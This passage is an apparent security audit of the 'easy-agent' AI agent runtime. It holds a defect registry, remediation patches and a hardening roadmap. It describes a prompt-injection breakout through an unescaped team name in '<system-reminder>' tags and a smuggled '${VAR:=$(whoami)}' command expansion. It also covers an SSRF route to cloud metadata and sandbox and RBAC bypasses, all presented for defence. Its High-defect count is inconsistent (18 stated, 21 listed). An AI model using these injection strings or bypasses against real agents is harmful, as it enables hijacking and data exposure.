2. `<App>` lacks a React `<ErrorBoundary>`.
3. When an unexpected error occurs during rendering or async dispatch, Node.js crashes immediately without restoring terminal settings. The terminal is left trapped in raw mode (`setRawMode(true)`), with character echo disabled, line buffering broken, and the cursor invisible.

#### 4.4.2 Unhandled Asynchronous `EPIPE` Stream Errors on Subprocess Stdin
In `src/hooks/executor.ts:161` and `src/ui/hooks/useStatusLine.ts:85`, `child.stdin.end(jsonInput)` is called without an `.on("error", ...)` listener. When a child process terminates before reading its input pipe, Node.js emits an unhandled `Error: write EPIPE` on `stdin`, crashing the entire application.

---

### 4.5 Memory & Resource Leak Vulnerabilities

#### 4.5.1 Unbounded Memory Growth in `TelemetryTracer._recordedSpans`
In `src/services/telemetry/tracer.ts:21, 91-93`, `TelemetryTracer` is a global singleton that appends every span record to `this._recordedSpans = []` without a maximum capacity, TTL, or ring-buffer eviction. In long-running REPL sessions or daemon workflows, memory grows monotonically until Node.js encounters an Out-Of-Memory (`heap allocation failure`) crash.

#### 4.5.2 Listener Accumulation in MCP Reconnect Cycles
In `src/services/mcp/client.ts:188-191`, event listeners are attached to `mcpSubscriptionManager` on each connection attempt without removing previous listeners, triggering Node.js `MaxListenersExceededWarning` and leaking closure scopes over time.

---

## 5. Deep Dive R4: Testing System & Adversarial Coverage Analysis

```
┌────────────────────────────────────────────────────────────────────────────────────────┐
│                        TESTING POSTURE & COVERAGE DISCREPANCIES                        │
├──────────────────────────┬──────────────────────┬──────────────────────────────────────┤
│ Test Tier                │ Declared Posture     │ Actual Implementation Reality        │
├──────────────────────────┼──────────────────────┼──────────────────────────────────────┤
│ Tier 1–4 Acceptance     │ 100% Pass (17 Feat.) │ Asserts on IN-FILE MIRROR CLASSES in │
│ (m9-m10-acceptance.e2e)  │                      │ test file; 0% calls to src/ modules. │
├──────────────────────────┼──────────────────────┼──────────────────────────────────────┤
│ RBAC Integration Test    │ Fully Verified       │ Tests unit math only; RBAC is dead   │
│                          │                      │ code never wired to checkPermission. │
├──────────────────────────┼──────────────────────┼──────────────────────────────────────┤
│ Windows Sandbox Test     │ Fully Verified       │ Asserts on string template output;   │
│                          │                      │ 0% write-containment assertions.     │
├──────────────────────────┼──────────────────────┼──────────────────────────────────────┤
│ WebFetch Pinned Dispatch │ Tested in Stage31    │ fetchUrlContent / PinnedSocket are   │
│                          │                      │ never invoked in any test.           │
├──────────────────────────┼──────────────────────┼──────────────────────────────────────┤
│ CI / CD Automation       │ Comprehensive        │ package.json & ci.yml OMIT all E2E   │
│                          │                      │ and Adversarial test suites.         │
└──────────────────────────┴──────────────────────┴──────────────────────────────────────┘
```

### 5.1 Tier 1–5 Test Architecture Planning vs. Implementation Reality
`TEST_INFRA.md` defines a 5-tier testing architecture:
- **Tier 1**: Discrete feature validation against specifications.
- **Tier 2**: Parameter boundary & corner cases (CJK, large tables, SSRF).
- **Tier 3**: Cross-feature interaction pipelines (MCP + Skills + Sandbox + Telemetry).
- **Tier 4**: Real-world domain workflows (multi-agent teams, bioinformatics, signed plugins).
- **Tier 5**: Adversarial stress testing (AST bypasses, TOCTOU SSRF, concurrency races).

While Tier 5 unit assertions in `tests/adversarial/security-concurrency-stress.test.ts` provide genuine testing for Bash AST and TaskStore locks, Tiers 1–4 suffer from widespread mock divergence.

### 5.2 Critical SUT Divergence in Flagship Acceptance Suite
In `tests/e2e/m9-m10-acceptance.e2e.test.ts:95-489`, the flagship acceptance test suite **redefines duplicate in-file mirror classes**:
```ts
// tests/e2e/m9-m10-acceptance.e2e.test.ts:117-176
export class SkillDagEngine { ... }
export const RBAC_POLICIES: Record<RbacRole, RolePolicy> = { ... };
export function validateRbacAction(...) { ... }
export class TelemetryTracer { ... }
export async function computePluginTreeHash(...) { ... }
```
Tests F01–F17, B01–B07, X01–X05, and R01–R04 instantiate and test these local functions rather than importing `SkillDag` from `src/services/skills/dag.ts`, `validateRbacAction` from `src/permissions/rbac.ts`, or `TelemetryTracer` from `src/services/telemetry/tracer.ts`.
**Critical Implication**: Any bug, regression, or breaking change in the actual `src/` codebase will go completely undetected while the acceptance suite reports 100% green.

### 5.3 Mock Fidelity & Testing Gaps
1. **Untested WebFetch Socket Dispatcher**: `src/tools/webFetch/fetcher.ts` contains the core `createPinnedLookup` and `https.request` socket-pinning logic. A codebase-wide search confirms that `fetchUrlContent` and `fetchWithIpPinning` are **never called in any test**. Tests only call `validateFetchUrl(url)`.
2. **Unverified Multi-Level Process Tree Termination**: `tests/unit/processTree.test.ts` only spawns a single top-level Node process; it never verifies multi-level process trees (parent -> child -> grandchild) or verifies process termination on Windows.
3. **PowerShell Completely Untested**: No adversarial or syntax tests exist for PowerShell tool execution.

### 5.4 CI/CD Pipeline Exclusions
In `package.json:18-22` and `.github/workflows/ci.yml:35-37`:
```json
"scripts": {
  "test": "tsx --test \"tests/unit/**/*.test.ts\"",
  "test:unit": "tsx --test \"tests/unit/**/*.test.ts\"",
  "test:integration": "tsx --test --test-concurrency=1 \"tests/integration/*.test.ts\"",
  "test:all": "tsx --test --test-concurrency=1 \"tests/unit/**/*.test.ts\" \"tests/integration/*.test.ts\""
}
```
`package.json` completely omits `tests/adversarial/` (Tier 5) and `tests/e2e/` (Tiers 1–4). GitHub Actions CI executes `npm run test:all`, meaning that **adversarial security tests and E2E acceptance suites are never run during pull requests or builds**.

### 5.5 Prompt Injection in Agent Teams & Flaky Sleep Synchronization
1. **Prompt Injection in `<system-reminder>` Tags**: `src/agents/teamPromptInjection.ts:84-88` interpolates `active.teamName` and teammate metadata directly into `<system-reminder>` XML strings without escaping `<` or `>`. An attacker-controlled team name `team</system-reminder>\n[INJECTED SYSTEM PROMPT]` breaks out of the system tag.
2. **Flaky Non-Deterministic Sleep Synchronization**: `tests/integration/mcp.test.ts:290-327` and `tests/integration/agents.test.ts:642` rely on hardcoded `setTimeout` intervals and wall-clock execution limits (`safeElapsed < 100ms`), causing intermittent failures on constrained CI runners.

---

## 6. Comprehensive Master Defect & Limitation Registry

### 6.1 Summary Master Registry Table

| Defect ID | Severity | Category / Domain | Target File & Line Range | Defect Summary Description |
|---|:---:|---|---|---|
| **DEF-01** | **Critical** | MCP & Reconnection | `src/services/mcp/client.ts:340-344`<br>`src/services/mcp/reconnect.ts:224` | Reconnection FSM self-cancels during cleanup; infinite 1-second busy loop. |
| **DEF-02** | **Critical** | Skill DAG & Gating | `src/tools/skillTool.ts:146-149`<br>`src/services/skills/preconditions.ts:159` | `skillTool` omits available skills/tools; DAG prerequisite checks bypassed. |
| **DEF-03** | **Critical** | Headless Daemon | `src/entrypoint/headless.ts:319-422`<br>`src/utils/taskOutput.ts:110` | Stream-JSON tail polling advances offset on partial write parse error; event loss. |
| **DEF-04** | **Critical** | RBAC Governance | `src/permissions/permissions.ts:605`<br>`src/core/agenticLoop/toolExecution.ts:163` | RBAC engine disconnected from `checkPermission`; Auditor role runs write tools. |
| **DEF-05** | **Critical** | Cross-Platform Sandbox | `src/sandbox/drivers/windowsToken.ts:38-60`<br>`src/sandbox/drivers/windowsToken.ts:78` | WindowsTokenDriver is a placebo (`Invoke-Expression`); 0% sandbox isolation. |
| **DEF-06** | **Critical** | WebFetch SSRF Defense | `src/tools/webFetch/urlValidation.ts:56-117` | `isPrivateIPv6` misses NAT64 `64:ff9b::`, 6to4 `2002::`, uncompressed `::ffff:`. |
| **DEF-07** | **Critical** | Plugin Supply Chain | `src/plugins/verifySignature.ts:719-724`<br>`src/plugins/install.ts:78` | Embedded self-signed public key validates untrusted plugins in permissive mode. |
| **DEF-08** | **Critical** | Filesystem Portability | `src/tools/editCore.ts:51-77` | CRLF vs LF line ending mismatch causes all multi-line edits to fail on Windows. |
| **DEF-09** | **Critical** | Filesystem Portability | `src/tools/grepTool.ts:19-26`<br>`src/tools/globTool.ts:17-24, 74-80` | Grep/Glob hardcode `sh` and Unix `find`; breaks on standard Windows systems. |
| **DEF-10** | **Critical** | Terminal & UI | `src/ui/components/InputPrompt.tsx:52-59`<br>`src/ui/hooks/useTextInput.ts:130-139` | UTF-16 code-unit indexing slices Unicode surrogate pairs and corrupts emojis. |
| **DEF-11** | **Critical** | Process Lifecycle | `src/tools/bashTool.ts:152-161`<br>`src/services/mcp/transports.ts:183` | `child.kill()` leaves orphan process trees; MCP stdio `.pid` defect skips kill. |
| **DEF-12** | **High** | Testing SUT Fidelity | `tests/e2e/m9-m10-acceptance.e2e.test.ts:95` | Acceptance suite asserts against in-file duplicate classes, not `src/` modules. |
| **DEF-13** | **High** | CI/CD Infrastructure | `package.json:18-22`<br>`.github/workflows/ci.yml:35-37` | CI `test:all` completely omits `tests/adversarial/` and `tests/e2e/` suites. |
| **DEF-14** | **High** | Shell AST Hardening | `src/tools/bashParser.ts:260-286` | `isDangerousSedScript` ignores standalone `w`, `W`, `r`, `a`, `i`, `c` commands. |
| **DEF-15** | **High** | Shell AST Hardening | `src/tools/bashParser.ts:119-145` | AST tokenizer fails to validate parameter expansions `${VAR:=$(whoami)}`. |
| **DEF-16** | **High** | Windows Shell Security | `src/tools/powerShellTool.ts:39, 63-66` | PowerShell tool executes unconfined commands without AST gating or sandboxing. |
| **DEF-17** | **High** | Sandbox Isolation | `src/sandbox/drivers/linuxBwrap.ts:114-117`<br>`src/sandbox/drivers/macosSeatbelt.ts:75` | Host environment variables and API keys leaked to sandboxed processes. |
| **DEF-18** | **High** | Sandbox Reliability | `src/sandbox/drivers/linuxBwrap.ts:84-88` | `--tmpfs` on denied regular file paths causes Bubblewrap startup crash. |
| **DEF-19** | **High** | Sandbox Bypass | `src/sandbox/shouldUseSandbox.ts:67-72` | One matching `excludedCommands` pattern disables sandbox for entire command chain. |
| **DEF-20** | **High** | RBAC Governance | `src/permissions/rbac.ts:372-375` | Missing trailing path separator in `validateRbacPath` allows sibling traversal. |
| **DEF-21** | **High** | RBAC Governance | `src/permissions/rbac.ts:464-474` | `validateRbacCommand` validates only the first token of compound commands. |
| **DEF-22** | **High** | RBAC Governance | `src/core/agenticLoop/toolExecution.ts:178` | PreToolUse hook `allow` verdict unconditionally overrides hard denials. |
| **DEF-23** | **High** | Filesystem Portability | `src/tools/pathUtils.ts:29-31`<br>`src/ui/components/MemoryPicker.tsx:33` | `expandHome` uses `process.env.HOME`, resolving to filesystem root on Windows. |
| **DEF-24** | **High** | Process Lifecycle | `src/utils/processTree.ts:35-40` | POSIX process group signaling throws `ESRCH` without `detached: true`. |
| **DEF-25** | **High** | Exception Handling | `src/entrypoint/cli.ts:458-473`<br>`src/ui/App.tsx:60` | No top-level error handlers or React ErrorBoundary; terminal trapped in raw mode. |
| **DEF-26** | **High** | Stream Robustness | `src/hooks/executor.ts:161`<br>`src/ui/hooks/useStatusLine.ts:85` | Unhandled async `EPIPE` stream errors on `child.stdin` crash Node.js process. |
| **DEF-27** | **High** | Memory Management | `src/services/telemetry/tracer.ts:21, 91` | Unbounded `_recordedSpans` array grows monotonically until Node.js OOM. |
| **DEF-28** | **High** | Concurrency & State | `src/state/asyncAgentStore.ts:153, 197` | `completeAsyncAgent` overwrites `killAsyncAgent` aborted status on completion. |
| **DEF-29** | **High** | Concurrency & State | `src/state/taskStore.ts:49-84, 319-343` | Windows atomic rename on `proper-lockfile` locked target throws `EPERM`/`EBUSY`. |
| **DEF-30** | **High** | Concurrency & State | `src/state/taskStore.ts:398-427, 476` | Non-transactional `blockTask` allows dependency cycles, causing task deadlocks. |
| **DEF-31** | **High** | Concurrency Control | `src/tools/agent/asyncLauncher.ts:104` | Unbounded background subagent execution without concurrency pool throttling. |
| **DEF-32** | **High** | Prompt Injection | `src/agents/teamPromptInjection.ts:84` | Unescaped team name and agent metadata in `<system-reminder>` XML tags. |
| **DEF-33** | **Medium** | MCP Timeout | `src/services/mcp/fetchTools.ts:98-109` | Missing timeout and `AbortSignal` propagation on MCP `tools/call` requests. |
| **DEF-34** | **Medium** | Sandbox Security | `src/sandbox/macosProfile.ts:10, 109` | MacOS Seatbelt profile permits unrestricted file reads (`(allow file-read*)`). |
| **DEF-35** | **Medium** | WebFetch Security | `src/tools/webFetch/preapproved.ts:93` | UGC domains (`huggingface.co`) preapproved without URL path scoping. |
| **DEF-36** | **Medium** | WebFetch Protocol | `src/tools/webFetch/fetcher.ts:140-146` | Unconditional HTTPS upgrade breaks legitimate plain HTTP internal endpoints. |
| **DEF-37** | **Medium** | Concurrency & State | `src/session/storage.ts:359` | Subagent session ID overwrites primary session pointer in `sessions/latest`. |
| **DEF-38** | **Medium** | Package Dependency | `src/ui/utils/transcriptLines.ts:15` | Phantom dependency: `wrap-ansi` imported without declaration in `package.json`. |
| **DEF-39** | **Medium** | UI Responsiveness | `src/ui/components/TeammateViewer.tsx:120` | Hardcoded 80-column layout assumptions wrap and corrupt narrow terminals. |
| **DEF-40** | **Medium** | Resource Management | `src/services/mcp/client.ts:188-191` | Event listener accumulation during MCP reconnection cycles leaks memory. |
| **DEF-41** | **Medium** | Test Flakiness | `tests/integration/mcp.test.ts:290` | Non-deterministic `setTimeout` polling causes intermittent CI failures. |

---

### 6.2 Detailed Defect Entries

#### [DEF-01] MCP Reconnection FSM Self-Cancellation & Infinite Busy Spin
- **Target Files**: `src/services/mcp/client.ts:340-344`, `src/services/mcp/reconnect.ts:208-257`
- **Failure Mechanism**: `existing.cleanup()` invokes `mcpReconnectManager.cancel(name)`, deleting the active session from `this.sessions`. On connection failure, `scheduleReconnect` instantiates a new session with `attempt: 1`, resetting backoff delay to 1s indefinitely.
- **Remediation Code**:
```ts
// src/services/mcp/client.ts
export async function evictServerConnection(
  name: string,
  config: ScopedMcpServerConfig,
  preserveReconnectSession = false,
): Promise<void> {
  const key = getCacheKey(name, config);
  connectionCache.delete(key);
  const existing = activeConnections.get(name);
  if (existing) {
    activeConnections.delete(name);
    try {
      if (!preserveReconnectSession) {
        mcpReconnectManager.cancel(name);
      }
      await existing.cleanup(preserveReconnectSession);
    } catch (error) {
      debugLog("mcp", `[${name}] cleanup failed: ${(error as Error).message}`);
    }
  }
}
```

---

#### [DEF-02] Skill DAG Runtime Precondition & Whitelist Gating Bypass
- **Target Files**: `src/tools/skillTool.ts:146-149`, `src/services/skills/preconditions.ts:159, 282`
- **Failure Mechanism**: `skillTool.ts` does not pass `availableSkills` and `availableTools` to `evaluateSkillPreconditions`, causing dependency validation loops to be skipped entirely.
- **Remediation Code**:
```ts
// src/tools/skillTool.ts
import { getAllUserInvocableSkills } from "../services/skills/registry.js";
import { getAllTools } from "./index.js";

// Inside skillTool.call:
const allSkills = getAllUserInvocableSkills();
const availableSkills = new Set(allSkills.map((s) => s.skillId ?? s.name));
const availableTools = new Set(getAllTools().map((t) => t.name));

const checkRes = evaluateSkillPreconditions(skill, {
  cwd: context.cwd,
  sessionScientificState: context.sessionScientificState,
  availableSkills,
  availableTools,
});
```

---

#### [DEF-04] RBAC Engine Disconnected from Live Tool Execution Loop
- **Target Files**: `src/permissions/permissions.ts:605-620`, `src/core/agenticLoop/toolExecution.ts:163-172`
- **Failure Mechanism**: `checkPermission` in `permissions.ts` only evaluates legacy glob rules and has zero references to `settings.role` or `rbac.ts`. An `auditor` role executes all write tools without hindrance.
- **Remediation Code**:
```ts
// src/permissions/permissions.ts
import { resolveRolePolicy, validateRbacAction } from "./rbac.js";

export async function checkPermission(params: PermissionCheckParams): Promise<PermissionResponse> {
  const settings = params.settings ?? (await loadPermissionSettings(params.cwd));
  
  // ─── First-Order RBAC Policy Evaluation ────────────────────────────
  const activeRolePolicy = resolveRolePolicy(settings as any);
  const rbacVerdict = validateRbacAction(activeRolePolicy, params.tool.name, params.input, params.cwd);
  if (!rbacVerdict.allowed) {
    return {
      behavior: "deny",
      reason: `[RBAC Policy '${activeRolePolicy.role}'] ${rbacVerdict.reason}`,
      request: {
        toolName: params.tool.name,
        input: params.input,
        summary: summarizePermissionRequest(params.tool.name, params.input),
        risk: "High risk: operation denied by active RBAC policy",
        ruleHint: params.tool.name,
      },
    };
  }
  // Proceed with existing rule checks...
```

---

#### [DEF-06] IPv4-Mapped IPv6 & Translation Prefix SSRF Bypass
- **Target Files**: `src/tools/webFetch/urlValidation.ts:56-117`
- **Failure Mechanism**: Prefix checking fails on uncompressed IPv4-mapped IPv6, NAT64 `64:ff9b::`, and 6to4 `2002::`, allowing SSRF to loopback and cloud metadata (`169.254.169.254`).
- **Remediation Code**:
```ts
// src/tools/webFetch/urlValidation.ts
export function isPrivateIPv6(rawHost: string): boolean {
  const host = rawHost.replace(/^\[|\]$/g, "").toLowerCase();
  const cleanHost = host.split("%")[0] || "";

  // 1. Check NAT64 Translation Prefix (64:ff9b::/96)
  if (cleanHost.startsWith("64:ff9b::") || cleanHost.startsWith("0064:ff9b::")) {
    const tail = cleanHost.slice(cleanHost.indexOf("::") + 2);
    if (/^\d{1,3}(\.\d{1,3}){3}$/.test(tail)) return isPrivateIPv4(tail);
  }

  // 2. Check IPv4-Mapped IPv6 (standard, zero-padded, or uncompressed)
  const mappedMatch = cleanHost.match(/(?:^|:)(?:ffff|0000:ffff):(\d{1,3}(?:\.\d{1,3}){3})$/i);
  if (mappedMatch) {
    return isPrivateIPv4(mappedMatch[1]!);
  }

  // 3. Check 6to4 Prefix (2002::/16)
  if (cleanHost.startsWith("2002:")) {
    const parts = cleanHost.split(":");
    if (parts.length >= 3) {
      const h1 = parseInt(parts[1] || "0", 16);
      const h2 = parseInt(parts[2] || "0", 16);
      if (!isNaN(h1) && !isNaN(h2)) {
        const v4 = `${(h1 >> 8) & 0xff}.${h1 & 0xff}.${(h2 >> 8) & 0xff}.${h2 & 0xff}`;
        return isPrivateIPv4(v4);
      }
    }
  }

  // Standard loopback and unique-local checks
  if (cleanHost === "::1" || cleanHost === "0:0:0:0:0:0:0:1") return true;
  if (cleanHost.startsWith("fc") || cleanHost.startsWith("fd")) return true;
  if (cleanHost.startsWith("fe80:")) return true;
  return false;
}
```

---

#### [DEF-08] Windows CRLF (`\r\n`) vs LF (`\n`) Line Ending Edit Failure
- **Target Files**: `src/tools/editCore.ts:51-77`
- **Failure Mechanism**: Exact substring matching via `indexOf` fails on CRLF files when the LLM emits LF line endings.
- **Remediation Code**:
```ts
// src/tools/editCore.ts
export function normalizeLineEndings(str: string): string {
  return str.replace(/\r\n/g, "\n");
}

export function applyEditToContent(
  content: string,
  edit: SingleEdit,
): { content: string; replacements: number } {
  const isCrlf = content.includes("\r\n");
  const normalizedContent = normalizeLineEndings(content);
  const oldString = normalizeLineEndings(normalizeQuotes(edit.old_string));
  const newString = normalizeLineEndings(normalizeQuotes(edit.new_string));

  if (!oldString) throw new EditError("old_string must not be empty");
  if (oldString === newString) throw new EditError("old_string and new_string are identical");

  const occurrences = countOccurrences(normalizedContent, oldString);
  if (occurrences === 0) throw new EditError("old_string not found");
  if (!edit.replace_all && occurrences > 1) {
    throw new EditError(`old_string matched ${occurrences} times; set replace_all=true or provide surrounding context`);
  }

  let updated = edit.replace_all
    ? normalizedContent.split(oldString).join(newString)
    : normalizedContent.replace(oldString, newString);

  if (isCrlf) {
    updated = updated.replace(/\n/g, "\r\n");
  }

  return { content: updated, replacements: edit.replace_all ? occurrences : 1 };
}
```

---

#### [DEF-10] UTF-16 Code-Unit Indexing Corrupts Unicode Surrogate Pairs & Emojis
- **Target Files**: `src/ui/components/InputPrompt.tsx:52-59`, `src/ui/hooks/useTextInput.ts:130-139`
- **Failure Mechanism**: Slicing strings by raw 16-bit code unit index cuts surrogate pairs in half, corrupting Unicode state and failing display column alignment.
- **Remediation Code**:
```ts
// src/ui/utils/unicodeGrapheme.ts
const segmenter = new Intl.Segmenter(undefined, { granularity: "grapheme" });

export function getGraphemeSegments(text: string): { segment: string; index: number }[] {
  return Array.from(segmenter.segment(text)).map((s) => ({ segment: s.segment, index: s.index }));
}

export function deletePreviousGrapheme(value: string, cursor: number): { value: string; cursor: number } {
  if (cursor <= 0) return { value, cursor: 0 };
  const segments = getGraphemeSegments(value.slice(0, cursor));
  if (segments.length === 0) return { value, cursor: 0 };
  const lastSeg = segments[segments.length - 1]!;
  const nextValue = value.slice(0, lastSeg.index) + value.slice(cursor);
  return { value: nextValue, cursor: lastSeg.index };
}
```

---

#### [DEF-11] Process Tree Orphan Leaks & MCP Transport `.pid` Defect
- **Target Files**: `src/tools/bashTool.ts:152-161`, `src/services/mcp/transports.ts:183-186`
- **Failure Mechanism**: `child.kill()` fails to signal process trees on Windows and POSIX; MCP transports fail to locate `.pid` on `StdioClientTransport`.
- **Remediation Code**:
```ts
// src/services/mcp/transports.ts
preCleanup: async () => {
  const rawTransport = transport as unknown as {
    serverProcess?: { pid?: number };
    _process?: { pid?: number };
    process?: { pid?: number };
  };
  const pid = rawTransport.serverProcess?.pid ?? rawTransport._process?.pid ?? rawTransport.process?.pid;
  await escalatedKill(name, pid);
},

// src/tools/bashTool.ts & powerShellTool.ts
import { killProcessTree } from "../utils/processTree.js";

const terminateChildTree = () => {
  if (child.pid) {
    killProcessTree(child.pid).catch(() => {});
  }
};
```

---

#### [DEF-27] Unbounded Memory Growth in `TelemetryTracer._recordedSpans`
- **Target Files**: `src/services/telemetry/tracer.ts:21, 91-93`
- **Failure Mechanism**: Monotonically appending to `_recordedSpans` array without a maximum cap or eviction causes heap exhaustion (OOM).
- **Remediation Code**:
```ts
// src/services/telemetry/tracer.ts
const MAX_RECORDED_SPANS = 1000;

export class TelemetryTracer {
  private _recordedSpans: SpanRecord[] = [];

  public async recordSpan(span: TelemetrySpan): Promise<void> {
    if (!this._enabled) return;
    const record = span.toSpanRecord();
    this._recordedSpans.push(record);
    if (this._recordedSpans.length > MAX_RECORDED_SPANS) {
      this._recordedSpans.splice(0, this._recordedSpans.length - MAX_RECORDED_SPANS);
    }
    for (const exporter of this._exporters) {
      try {
        await exporter.export([record]);
      } catch (err) {
        debugLog("telemetry", `Exporter error: ${(err as Error).message}`);
      }
    }
  }
}
```

---

## 7. Phased Remediation & Architectural Evolution Roadmap

```
  ┌──────────────────────────────────────────────────────────────────────────────────┐
  │                        THREE-PHASE EVOLUTION ROADMAP                             │
  ├──────────────────────────────────────────────────────────────────────────────────┤
  │  Phase 1 (Week 1–2): P0/P1 Hotfixes & Defensive Hardening                        │
  │  ├── 1.1 CRLF Edit Normalization (DEF-08)                                        │
  │  ├── 1.2 RBAC Execution Integration into checkPermission (DEF-04)                │
  │  ├── 1.3 WebFetch IPv6 Translation Prefix SSRF Defense (DEF-06)                  │
  │  ├── 1.4 Process Tree Termination & MCP PID Fix (DEF-11)                         │
  │  ├── 1.5 Cross-Platform Grep/Glob (where/which) Detection (DEF-09)              │
  │  ├── 1.6 MCP Auto-Reconnect FSM Session Retention (DEF-01)                       │
  │  ├── 1.7 Top-Level Uncaught Exception TTY Restoration (DEF-25)                   │
  │  └── 1.8 Add wrap-ansi to package.json & Include Adversarial in CI (DEF-13, 38) │
  ├──────────────────────────────────────────────────────────────────────────────────┤
  │  Phase 2 (Month 1): P1/P2 System Hardening & Platform Parity                     │
  │  ├── 2.1 Unicode Intl.Segmenter Line Editor & CJK Terminal Layout (DEF-10, 39)   │
  │  ├── 2.2 Win32 Job Objects / Token Sandboxing Driver (DEF-05)                   │
  │  ├── 2.3 Strict Plugin Keyring Cryptographic Enforcement (DEF-07)                │
  │  ├── 2.4 Bounded Ring-Buffer for Telemetry Spans (DEF-27)                        │
  │  ├── 2.5 Refactor E2E Acceptance Suite to Import Real src/ SUT (DEF-12)          │
  │  └── 2.6 Subagent Concurrency Limiter Semaphore (DEF-31)                         │
  ├──────────────────────────────────────────────────────────────────────────────────┤
  │  Phase 3 (Quarter 1–2): Architectural Evolution & Long-Term Refactoring           │
  │  ├── 3.1 Multi-Tenant Dependency Injection Container (Kill Global Singletons)    │
  │  ├── 3.2 Native Pluggable Sandbox Driver SPI (Linux/macOS/Windows)               │
  │  ├── 3.3 Declarative RBAC Policy Engine DSL with Fine-Grained Path Grants        │
  │  └── 3.4 Backpressure-Aware Asynchronous NDJSON Streaming Bus                    │
  └──────────────────────────────────────────────────────────────────────────────────┘
```

### 7.1 Phase 1: P0/P1 Immediate Hotfixes (Weeks 1–2)
1. **CRLF Line-Ending Normalization**: Apply patch to `src/tools/editCore.ts` to normalize `\r\n` $\leftrightarrow$ `\n`, restoring code editing functionality on Windows.
2. **Wire RBAC into `checkPermission`**: Invoke `validateRbacAction` at the entry point of `src/permissions/permissions.ts` to enforce role constraints.
3. **Patch SSRF IPv6 Translation Parsing**: Update `src/tools/webFetch/urlValidation.ts` to parse NAT64, 6to4, and zero-padded mapped addresses.
4. **Fix Process Tree Kills & MCP PID**: Wire `killProcessTree` into `bashTool.ts` and `powerShellTool.ts`; fix `serverProcess?.pid` property access in `mcp/transports.ts`.
5. **Cross-Platform Grep/Glob**: Replace `sh -lc command -v` with `process.platform === "win32" ? "where" : "which"`, and replace Unix `find` with in-process directory traversal.
6. **Fix MCP Reconnect FSM**: Prevent `cancel(name)` from firing during automated eviction cleanup in `src/services/mcp/client.ts`.
7. **Install Top-Level Error Handlers**: Register `uncaughtException` and `unhandledRejection` handlers in `cli.ts` that guarantee `setRawMode(false)` and cursor restoration.
8. **CI & Dependency Hotfixes**: Add `"wrap-ansi": "^9.0.0"` to `package.json` and update `npm run test:all` and `.github/workflows/ci.yml` to execute `tests/adversarial/` and `tests/e2e/`.

### 7.2 Phase 2: P1/P2 System Hardening (Month 1)
1. **Unicode Grapheme Cluster Line Editor**: Replace UTF-16 code-unit string indexing in `InputPrompt.tsx` and `useTextInput.ts` with `Intl.Segmenter` and `string-width`.
2. **Win32 Job Objects Sandboxing**: Implement native Win32 Job Object isolation with `JOB_OBJECT_LIMIT_KILL_ON_JOB_CLOSE` and token restrictions on Windows.
3. **Keyring-Backed Plugin Verification**: Require explicit public key distribution via trusted keyrings, rejecting untrusted embedded keys in signatures.
4. **Bounded Telemetry Buffer**: Enforce a 1,000-span FIFO capacity cap in `TelemetryTracer`.
5. **Real SUT Acceptance Suite Refactoring**: Rewrite `tests/e2e/m9-m10-acceptance.e2e.test.ts` to import and execute genuine production modules from `src/`.
6. **Async Subagent Concurrency Semaphore**: Introduce `AsyncSemaphore` in `asyncLauncher.ts` to throttle background agent spawning.

### 7.3 Phase 3: P2/P3 Architectural Evolution & Long-Term Refactoring (Quarters 1–2)
1. **Multi-Tenant Dependency Injection Container**: Refactor all global module singletons (`asyncAgentStore`, `skillRegistry`, `mcpClientManager`, `todoStore`) into request-scoped container instances, enabling multi-session and multi-tenant hosting.
2. **Unified Native Sandbox SPI**: Construct an abstract sandboxing driver interface (`SandboxDriver`) with concrete implementations for Linux (`bwrap` / user namespaces), macOS (Seatbelt / Endpoint Security API), and Windows (AppContainer / Job Objects).
3. **Declarative RBAC DSL**: Transition from static code checks to a declarative YAML/JSON RBAC policy DSL supporting granular path patterns, tool verb constraints, and role hierarchy inheritance.
4. **Unified Async Reactive Event Bus**: Replace filesystem JSONL polling in headless mode with an in-memory Node.js `Transform` stream pipeline supporting native stream backpressure.

---

## 8. Independent Verification & Attestation Protocol

To independently verify all findings and validate remediations, execute the following commands:

```bash
# 1. Execute Unit & Feature Tests
npx tsx --test "tests/unit/**/*.test.ts"

# 2. Execute Integration Test Suite
npx tsx --test --test-concurrency=1 "tests/integration/*.test.ts"

# 3. Execute Tier 5 Adversarial Stress & Concurrency Suite
npx tsx --test tests/adversarial/security-concurrency-stress.test.ts

# 4. Execute WebFetch SSRF & DNS Pinning Defense Verification
npx tsx --test tests/adversarial/empirical-challenger-verification.test.ts

# 5. Verify Windows CRLF Multi-Line Editing
node -e "
const { applyEditToContent } = require('./dist/tools/editCore.js');
const crlf = 'line1\r\nline2\r\nline3\r\n';
const res = applyEditToContent(crlf, { old_string: 'line1\nline2', new_string: 'line1\nmodified' });
console.log('CRLF Edit Result:', res.replacements === 1 ? 'PASS' : 'FAIL');
"

# 6. Verify RBAC checkPermission Disconnect
node -e "
const { checkPermission } = require('./dist/permissions/permissions.js');
checkPermission({
  tool: { name: 'Write' },
  input: { path: 'test.txt', content: 'hello' },
  cwd: process.cwd(),
  mode: 'auto',
  settings: { role: 'auditor' }
}).then(r => console.log('Auditor Write Permission:', r.behavior)); // Current output: allow (VULNERABLE)
"
```

---

## Conclusion & Architectural Sign-Off
`easy-agent` exhibits an ambitious and modular vision for developer agents. However, addressing the **11 Critical** and **18 High** severity defects identified in this panoramic review is mandatory before deploying the runtime in enterprise or multi-user production environments. Executing the phased roadmap will elevate `easy-agent` from a pre-production prototype to an enterprise-grade, secure, cross-platform agent platform.
